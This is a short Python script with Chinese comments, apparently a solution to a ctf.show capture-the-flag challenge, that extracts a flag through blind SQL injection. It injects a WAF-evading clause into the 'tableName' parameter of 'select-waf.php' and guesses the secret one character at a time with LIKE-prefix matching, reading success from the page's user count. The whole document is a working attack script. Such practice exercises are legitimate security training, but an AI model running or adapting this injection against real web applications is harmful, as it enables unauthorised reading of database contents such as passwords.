import requests
import string
#不要用https
url = 'http://80452d2c-a388-4f59-a260-64fb2e9fc79b.challenge.ctf.show/select-waf.php'
dic = string.digits+string.ascii_lowercase+'-{}_'  # flag可能的字符
out = 'ctfshow{'  # 已经确定的部分
for j in range(0, 50):  
	# 为了确保flag完整输出，范围尽量大一点，观察到flag完全输出后结束运行即可
    for k in dic:
        payload = {'tableName': f"(ctfshow_user)where(pass)like'{out+k}%'"}  
        # 将每次更新后的out加上我们新增的一个猜测字符添加到payload
        # print(payload)
        re = requests.post(url, data=payload)
        # print(re.text)
        if '$user_count = 1;' in re.text:
            print(k)
            out += k
            break  # 回显1说明我们猜正确了，跳出内层循环，继续猜下一位
    print(out)

